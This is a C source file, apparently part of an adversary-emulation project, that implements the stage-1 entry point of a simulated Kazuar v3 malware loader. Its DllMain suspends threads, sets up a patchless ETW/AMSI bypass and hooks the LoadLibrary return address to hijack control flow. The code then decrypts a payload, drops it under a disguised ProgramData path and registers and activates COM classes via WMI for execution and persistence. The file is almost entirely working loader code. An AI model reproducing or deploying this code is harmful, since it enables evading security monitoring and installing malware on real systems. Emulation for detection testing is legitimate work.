// dllmain.c — Kazuar v3 Loader Simulation Entry Point
#include "global.h"

void ExecuteStage1Payload(void) {
    DebugLog("[Stage1] === COM Payload Operations ===");

#ifdef ENABLE_DECRYPT_PAYLOAD
    // Step A: Decrypt payload
    BYTE* pDecrypted = NULL;
    DWORD cbDecrypted = 0;

    WCHAR wszPayloadPath[MAX_PATH];
    GetModuleFileNameW(NULL, wszPayloadPath, MAX_PATH);
    WCHAR* pSlash = wcsrchr(wszPayloadPath, L'\\');
    if (pSlash) wcscpy_s(pSlash + 1, MAX_PATH - (pSlash - wszPayloadPath + 1), L"encrypted_payload.bin");

    if (DecryptPayloadFile(wszPayloadPath, &pDecrypted, &cbDecrypted)) {
        DebugLog("[Stage1] Payload decrypted");
    } else {
        DebugLog("[Stage1] No payload found — simulation mode");
    }
#endif

#ifdef ENABLE_WMI_REGISTRY
    // Step B: Copy ADODB.Stream reg via WMI
    CopyADODBStreamRegistration();
#endif

#ifdef ENABLE_COM_FOLDER
    // Step C: Create staging folder via Shell COM
    CreateFolderViaCOM(L"C:\\ProgramData", L"WindowsSupport");
    CreateFolderViaCOM(L"C:\\ProgramData\\WindowsSupport", L"Packages");
    CreateFolderViaCOM(L"C:\\ProgramData\\WindowsSupport\\Packages", L"Drivers");
#endif

#ifdef ENABLE_ADODB_WRITE
    // Step D: Write payload via ADODB.Stream
#ifdef ENABLE_DECRYPT_PAYLOAD
    if (pDecrypted && cbDecrypted > 0) {
        WriteFileViaADODB(
            L"C:\\ProgramData\\WindowsSupport\\Packages\\Drivers\\jtjdypzmb.yqg",
            pDecrypted, cbDecrypted);
    } else {
        const BYTE marker[] = "KAZUAR_SIM_STAGE2_PLACEHOLDER";
        WriteFileViaADODB(
            L"C:\\ProgramData\\WindowsSupport\\Packages\\Drivers\\jtjdypzmb.yqg",
            marker, sizeof(marker));
    }
#else
    const BYTE marker[] = "KAZUAR_SIM_STAGE2_PLACEHOLDER";
    WriteFileViaADODB(
        L"C:\\ProgramData\\WindowsSupport\\Packages\\Drivers\\jtjdypzmb.yqg",
        marker, sizeof(marker));
#endif
#endif

#ifdef ENABLE_WMI_REGISTRY
    // Step E: Register 3 COM CLSIDs via WMI
    LPCWSTR wszAssemblyPath = L"C:\\ProgramData\\WindowsSupport\\Packages\\Drivers\\jtjdypzmb.yqg";
    RegisterCOMClass(L"{D6BCEDD7-8E53-4769-9826-24954C975AAC}", wszAssemblyPath);
    RegisterCOMClass(L"{045CE7DB-2160-4067-BB86-0D54E20FA95D}", wszAssemblyPath);
    RegisterCOMClass(L"{5806CA31-7A57-4125-AC69-4D597BD5FE38}", wszAssemblyPath);
#endif

#ifdef ENABLE_COM_ACTIVATE
    // Step F: Activate COM classes
    ActivateCOMClasses();
#endif

#ifdef ENABLE_DECRYPT_PAYLOAD
    if (pDecrypted) FreeDecryptedPayload(pDecrypted);
#endif

    DebugLog("[Stage1] === COM Payload Operations complete ===");
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason != DLL_PROCESS_ATTACH)
        return TRUE;

    DebugLog("====== Kazuar v3 Loader Simulation — Stage 1 FULL ======");

    // Step 0: Suspend threads
#ifdef ENABLE_THREAD_SUSPEND
    SuspendOtherThreads();
#endif

    // Step 1: Patchless ETW/AMSI bypass
#if defined(ENABLE_ETW_BYPASS) || defined(ENABLE_AMSI_BYPASS)
    BOOL bEtw = FALSE, bAmsi = FALSE;
#ifdef ENABLE_ETW_BYPASS
    bEtw = TRUE;
#endif
#ifdef ENABLE_AMSI_BYPASS
    bAmsi = TRUE;
#endif
    if (!SetupPatchlessBypass(bEtw, bAmsi)) {
        DebugLog("[-] Patchless bypass failed");
    }
#endif

    // Step 2: Control Flow Redirection
#ifdef ENABLE_CONTROL_FLOW_REDIRECT
    TargetFunction();
    g_pTargetAddress = (UINT_PTR)SearchTargetAddress((LPCVOID)g_pNearTargetAddress);
    if (!g_pTargetAddress) { DebugLog("[-] Target address not found"); goto done; }

    g_pReturnLoadLibrary = GetLoadLibraryReturnAddress();
    if (!g_pReturnLoadLibrary) { DebugLog("[-] Return address not found"); goto done; }

    g_lpSavedBytes = SaveOriginalBytes((LPCVOID)g_pReturnLoadLibrary, 13);
    if (!g_lpSavedBytes) { DebugLog("[-] Save bytes failed"); goto done; }

    if (!HookAtAddress((LPVOID)g_pReturnLoadLibrary, (LPVOID)g_pTargetAddress)) {
        DebugLog("[-] Hook failed"); goto done;
    }
#else
    ExecuteStage1Payload();
#endif

done:
#ifdef ENABLE_THREAD_SUSPEND
    ResumeOtherThreads();
#endif

    DebugLog("====== Kazuar v3 Loader Simulation — Stage 1 done ======");
    return TRUE;
}
